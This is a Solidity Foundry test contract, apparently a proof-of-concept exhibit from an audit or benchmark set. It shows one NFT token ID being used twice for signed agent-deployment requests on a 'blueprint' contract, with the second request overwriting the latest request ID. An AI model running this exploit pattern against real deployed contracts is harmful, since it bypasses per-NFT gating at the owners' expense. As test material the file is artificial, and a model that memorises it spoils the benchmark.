// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L12_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;

    function _sign(bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(PK);
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        string memory prop = "proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";
        bytes32 pid = projectId;

        bytes memory sig1 = _sign(pid, prop, url1);
        bytes memory sig2 = _sign(pid, prop, url2);

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url1, sig1, 1);

        bool secondOk;
        bytes32 req2;
        try blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url2, sig2, 1) returns (bytes32 r) {
            req2 = r;
            secondOk = true;
        } catch {}
        vm.stopPrank();

        assertTrue(req1 != bytes32(0), "first request failed");
        assertTrue(secondOk, "second NFT request blocked");
        assertEq(blueprint.getLatestDeploymentRequestID(attacker), req2, "latest request not overwritten");
    }
}
